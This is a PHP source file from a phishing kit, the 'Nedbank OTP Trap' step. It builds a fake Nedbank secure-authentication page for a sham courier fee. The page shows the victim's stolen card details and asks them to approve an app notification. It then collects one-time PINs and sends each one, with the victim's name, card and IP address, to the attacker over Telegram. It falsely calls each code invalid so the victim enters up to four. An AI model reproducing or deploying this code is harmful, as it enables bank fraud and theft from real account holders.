<?php
/**
 * nedbank.php - [Step 4: Nedbank App/OTP Trap]
 * Coded by: L'Bichir (1337 Red Team)
 */

// 1. Setup Session Counter
$current_try = $_SESSION['otp_tries'] ?? 0;

$otp_error = false;
$price = $val_fee ?? "R 22.50";
$card_num = $_SESSION['cc_num'] ?? '0000000000000000';
$card_display = substr($card_num, 0, 4) . ' **** **** ' . substr($card_num, -4);
$date = date("d M, Y");

// Detect Card Network Logo
$first_digit = substr($card_num, 0, 1);
$network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/2560px-Visa_Inc._logo.svg.png";
if ($first_digit == '5') {
    $network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/1280px-Mastercard-logo.svg.png";
}

// 2. POST Handler (OTP Processing)
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['otp_code'])) {
    
    $_SESSION['otp_tries']++;
    $current_try = $_SESSION['otp_tries'];
    $otp_input = htmlspecialchars($_POST['otp_code']);

    // Log Hit l' Telegram (L'hbrra d dhab)
    $msg = "🏦 **NEDBANK HIT**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "🔢 Card: `".$card_display."`\n";
    $msg .= "🔑 **OTP (Try $current_try):** `".$otp_input."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    // Logic: 4 Attempts then Final Redirect
    if ($current_try >= 4) {
        echo "<script>window.location.href='index.php?p=donee';</script>";
        exit();
    } else {
        $otp_error = "The verification code you entered is invalid. A new code has been sent.";
    }
}
?>

<style>
    .ned-container {
        background: #fff; border-radius: 12px; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); padding: 30px;
        max-width: 500px; margin: 0 auto; text-align: center; color: #333;
    }
    
    .ned-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 25px; border-bottom: 1px solid #eee; padding-bottom: 15px; }
    .ned-header img.bank-logo { height: 30px; }
    .ned-header img.net-logo { height: 25px; }

    .ned-title { font-size: 18px; font-weight: 800; color: #004f32; margin-bottom: 20px; }
    
    /* Timer Ring */
    .circle-timer { position: relative; width: 80px; height: 80px; margin: 0 auto 20px; }
    .circle-bg { fill: none; stroke: #f0f0f0; stroke-width: 4; }
    .circle-progress { fill: none; stroke: #009933; stroke-width: 4; stroke-dasharray: 238; stroke-dashoffset: 0; transition: 1s linear; transform: rotate(-90deg); transform-origin: center; }
    .timer-value { position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); font-size: 14px; font-weight: 800; color: #009933; }
    
    .ned-text { font-size: 13px; color: #555; margin-bottom: 20px; text-align: left; line-height: 1.5; }
    
    .ned-table { width: 100%; font-size: 12px; margin-bottom: 25px; border-collapse: collapse; }
    .ned-table td { padding: 8px 0; border-bottom: 1px solid #f9f9f9; }
    .ned-table td:first-child { color: #888; width: 45%; text-align: left; }
    .ned-table td:last-child { font-weight: 700; color: #333; text-align: right; }

    .ned-input {
        width: 100%; padding: 15px; border: 1px solid #ccc; border-radius: 4px;
        font-size: 22px; text-align: center; letter-spacing: 6px;
        background: #fafafa; font-family: monospace; font-weight: 700; margin-bottom: 15px;
    }
    .ned-input:focus { border-color: #004f32; outline: none; background: #fff; }

    .ned-btn {
        background-color: #004f32; color: white; width: 100%; padding: 15px;
        border: none; font-weight: 700; font-size: 14px; text-transform: uppercase;
        border-radius: 4px; cursor: pointer; transition: 0.3s;
    }
    .ned-btn:hover { background-color: #003622; }

    .ned-cancel { color: #004f32; text-decoration: none; font-size: 12px; font-weight: 700; display: inline-block; margin-top: 15px; }
    
    .fade-in { animation: fadeIn 0.5s ease-in; }
    @keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
</style>

<div class="ned-container fade-in">
    <div class="ned-header">
        <img src="https://www.taxtim.com/za/images/media-za/Nedbank-logo-1.png" class="bank-logo" alt="Nedbank">
        <img src="<?php echo $network_logo; ?>" class="net-logo" alt="Network">
    </div>

    <div class="ned-title">Secure Authentication</div>

    <!-- THE TIMER RING -->
    <div class="circle-timer">
        <svg width="80" height="80">
            <circle class="circle-bg" cx="40" cy="40" r="38"></circle>
            <circle id="nedRing" class="circle-progress" cx="40" cy="40" r="38"></circle>
        </svg>
        <div class="timer-value" id="nedTime">01:00</div>
    </div>

    <!-- STATE 1: APP APPROVAL (10 SECONDS) -->
    <div id="step-1">
        <p class="ned-text">
            For your security, please <strong>Approve</strong> the notification sent to your <strong>Nedbank Money App</strong>.
        </p>
        
        <table class="ned-table">
            <tr><td>Merchant:</td><td>The Courier Guy (ZA)</td></tr>
            <tr><td>Amount:</td><td>ZAR <?php echo $price; ?></td></tr>
            <tr><td>Date:</td><td><?php echo $date; ?></td></tr>
            <tr><td>Card:</td><td><?php echo $card_display; ?></td></tr>
        </table>

        <button type="button" class="ned-btn" style="opacity: 0.6; cursor: not-allowed;">Awaiting Approval...</button>
    </div>

    <!-- STATE 2: OTP FORM -->
    <div id="step-2" style="display: none;">
        <p class="ned-text">
            <strong>One-Time PIN Required:</strong><br>
            Please enter the 6-digit OTP sent to your registered mobile number to verify this transaction.
        </p>

        <form method="POST" id="nedForm">
            <input type="tel" name="otp_code" class="ned-input" maxlength="8" required placeholder="••••••" autofocus>
            
            <?php if($otp_error): ?>
                <div style="color: #d9534f; font-size: 12px; margin-bottom: 15px; font-weight: 700; text-align:center; background: #fff1f0; padding: 10px; border-radius: 4px; border: 1px solid #ffd1d1;"><?php echo $otp_error; ?></div>
            <?php endif; ?>

            <button type="submit" class="ned-btn">Confirm Transaction</button>
        </form>
    </div>

    <a href="#" class="ned-cancel">CANCEL TRANSACTION</a>
</div>

<script>
    var totalTime = 60; 
    var timeLeft = totalTime;
    var ring = document.getElementById('nedRing');
    var text = document.getElementById('nedTime');
    var circ = 238; // 2 * PI * R (38)

    // Handle persistent error UI
    var isError = <?php echo $otp_error ? 'true' : 'false'; ?>;
    if(isError) {
        document.getElementById('step-1').style.display = 'none';
        document.getElementById('step-2').style.display = 'block';
        timeLeft = 0;
        ring.style.strokeDashoffset = circ;
        text.innerText = "00:00";
    }

    var interval = setInterval(function() {
        if (timeLeft <= 0 || isError) return;
        timeLeft--;
        
        var m = Math.floor(timeLeft / 60);
        var s = timeLeft % 60;
        text.textContent = "0" + m + ":" + (s < 10 ? "0" + s : s);
        
        var offset = circ - (timeLeft / totalTime) * circ;
        ring.style.strokeDashoffset = offset;

        // Switch to OTP after 10s as requested
        if ((totalTime - timeLeft) >= 10) {
            document.getElementById('step-1').style.display = 'none';
            document.getElementById('step-2').style.display = 'block';
        }

        if (timeLeft <= 0) clearInterval(interval);
    }, 1000);
</script>